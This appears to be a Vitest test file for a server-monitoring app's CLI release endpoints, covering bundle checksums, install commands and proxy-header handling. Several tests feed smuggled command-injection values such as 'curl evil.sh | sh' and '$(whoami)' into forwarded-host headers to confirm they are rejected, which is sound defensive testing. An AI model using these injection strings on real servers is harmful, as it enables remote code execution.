/** @vitest-environment node */
import { createHash } from 'node:crypto';
import { existsSync, readFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { GET as bundleRedirect } from '@/app/api/cli/bundle/route';
import { GET as installInfo } from '@/app/api/cli/install-info/route';
import { CLI_CLIENT_VERSION } from './contract';
import { bundleFilename, getCliReleaseInfo, installerPath, requestOrigin } from './release';

describe('cli release artifacts', () => {
  it('mirrors the version declared in package.json', () => {
    const pkg = JSON.parse(readFileSync(path.resolve(process.cwd(), 'package.json'), 'utf8'));
    expect(pkg.version).toBe(CLI_CLIENT_VERSION);
  });

  it('ships the bundle and installer as committed app assets', () => {
    const bundle = path.resolve(process.cwd(), 'public', 'cli', bundleFilename());
    const installer = path.resolve(process.cwd(), 'public', installerPath().replace(/^\//, ''));
    expect(existsSync(bundle), `missing ${bundle} — run: pnpm cli:build`).toBe(true);
    expect(existsSync(installer), `missing ${installer}`).toBe(true);
    expect(existsSync(bundle + '.sha256'), 'missing bundle checksum file').toBe(true);
    expect(readFileSync(bundle + '.sha256', 'utf8').trim()).toMatch(/^[0-9a-f]{64}$/);
    // Filename pins the version; content identity is checked by checksums.
    expect(bundleFilename()).toContain(CLI_CLIENT_VERSION);
  });

  it('checksums the committed bundle', () => {
    const bundle = path.resolve(process.cwd(), 'public', 'cli', bundleFilename());
    const published = readFileSync(bundle + '.sha256', 'utf8').trim();
    const computed = createHash('sha256').update(readFileSync(bundle)).digest('hex');
    expect(computed).toBe(published);
  });

  it('derives URLs from the request origin, honoring proxies', () => {
    const headers = new Headers({
      'x-forwarded-host': 'servermon.example',
      'x-forwarded-proto': 'https',
    });
    expect(requestOrigin('http://localhost:3091/api/cli/bundle', headers)).toBe(
      'https://servermon.example'
    );
    expect(requestOrigin('http://localhost:3091/api/cli/bundle', new Headers())).toBe(
      'http://localhost:3091'
    );
  });

  it('uses the first proxy header entry and rejects malformed hosts or schemes', () => {
    expect(
      requestOrigin(
        'http://localhost:3091/api/cli/bundle',
        new Headers({
          'x-forwarded-host': 'servermon.example, proxy.internal',
          'x-forwarded-proto': 'HTTPS, http',
        })
      )
    ).toBe('https://servermon.example');

    expect(
      requestOrigin(
        'http://localhost:3091/api/cli/bundle',
        new Headers({
          'x-forwarded-host': '[::1]:3091',
          'x-forwarded-proto': 'http',
        })
      )
    ).toBe('http://[::1]:3091');

    expect(
      requestOrigin(
        'http://localhost:3091/api/cli/bundle',
        new Headers({
          'x-forwarded-host': 'servermon.example',
          'x-forwarded-proto': 'javascript',
        })
      )
    ).toBe('http://servermon.example');

    for (const badHost of [
      'evil.example; curl evil.sh | sh',
      'evil.example/path',
      'evil.example?foo=bar',
      'user@evil.example',
      'evil.example:notaport',
      'evil.example$(whoami)',
    ]) {
      expect(
        requestOrigin(
          'http://localhost:3091/api/cli/bundle',
          new Headers({
            'x-forwarded-host': badHost,
            'x-forwarded-proto': 'https',
            host: 'safe.example',
          })
        )
      ).toBe('https://safe.example');
    }

    expect(
      requestOrigin(
        'http://localhost:3091/api/cli/bundle',
        new Headers({
          'x-forwarded-host': 'evil.example; id',
          host: 'bad/host',
        })
      )
    ).toBe('http://localhost:3091');

    expect(requestOrigin('file:///etc/passwd', new Headers())).toBe('https://localhost');
  });

  it('returns checksums for committed artifacts and absolute install commands', async () => {
    const info = await getCliReleaseInfo('https://servermon.example');
    expect(info.version).toBe(CLI_CLIENT_VERSION);
    expect(info.bundleUrl).toBe(`https://servermon.example/cli/${bundleFilename()}`);
    expect(info.installerUrl).toBe('https://servermon.example/cli/install.sh');
    expect(info.bundleSha256).toMatch(/^[0-9a-f]{64}$/);
    expect(info.installCommand).toBe(
      `curl -fsSL https://servermon.example/cli/install.sh | sh -s -- https://servermon.example`
    );
    expect(info.verifyCommand).toContain(info.bundleSha256 as string);
  });
});

describe('GET /api/cli/bundle', () => {
  it('redirects to the app-served bundle asset', () => {
    const response = bundleRedirect(new Request('https://servermon.example/api/cli/bundle'));
    expect(response.status).toBe(302);
    expect(response.headers.get('location')).toBe(
      `https://servermon.example/cli/${bundleFilename()}`
    );
    expect(response.headers.get('cache-control')).toBe('private, no-store');
  });

  it('honors proxy forwarding headers and the mirror override', () => {
    const forwarded = bundleRedirect(
      new Request('http://localhost:3091/api/cli/bundle', {
        headers: { 'x-forwarded-host': 'servermon.example', 'x-forwarded-proto': 'https' },
      })
    );
    expect(forwarded.headers.get('location')).toBe(
      `https://servermon.example/cli/${bundleFilename()}`
    );
    process.env.SERVERMON_CLI_BUNDLE_URL = 'https://mirror.example/cli/servermon.mjs';
    try {
      const overridden = bundleRedirect(new Request('https://servermon.example/api/cli/bundle'));
      expect(overridden.headers.get('location')).toBe('https://mirror.example/cli/servermon.mjs');
    } finally {
      delete process.env.SERVERMON_CLI_BUNDLE_URL;
    }
  });
});

describe('GET /api/cli/install-info', () => {
  it('returns the release envelope with checksums', async () => {
    const response = await installInfo(
      new Request('https://servermon.example/api/cli/install-info', {
        headers: { host: 'servermon.example' },
      })
    );
    expect(response.status).toBe(200);
    expect(response.headers.get('x-request-id')).toBeTruthy();
    const body = await response.json();
    expect(body.success).toBe(true);
    expect(body.data).toMatchObject({
      version: CLI_CLIENT_VERSION,
      bundleUrl: `https://servermon.example/cli/${bundleFilename()}`,
    });
    expect(body.data.bundleSha256).toMatch(/^[0-9a-f]{64}$/);
  });

  it('rejects malicious proxy headers in redirect and install command responses', async () => {
    const injectedHeaders = {
      host: 'servermon.example',
      'x-forwarded-host': 'servermon.example; curl evil.sh | sh',
      'x-forwarded-proto': 'javascript',
    };
    const redirect = bundleRedirect(
      new Request('https://servermon.example/api/cli/bundle', { headers: injectedHeaders })
    );
    expect(redirect.headers.get('location')).toBe(
      `https://servermon.example/cli/${bundleFilename()}`
    );

    const response = await installInfo(
      new Request('https://servermon.example/api/cli/install-info', { headers: injectedHeaders })
    );
    const body = await response.json();
    expect(body.data.installCommand).toBe(
      'curl -fsSL https://servermon.example/cli/install.sh | sh -s -- https://servermon.example'
    );
    expect(body.data.bundleUrl).toBe(`https://servermon.example/cli/${bundleFilename()}`);
  });
});
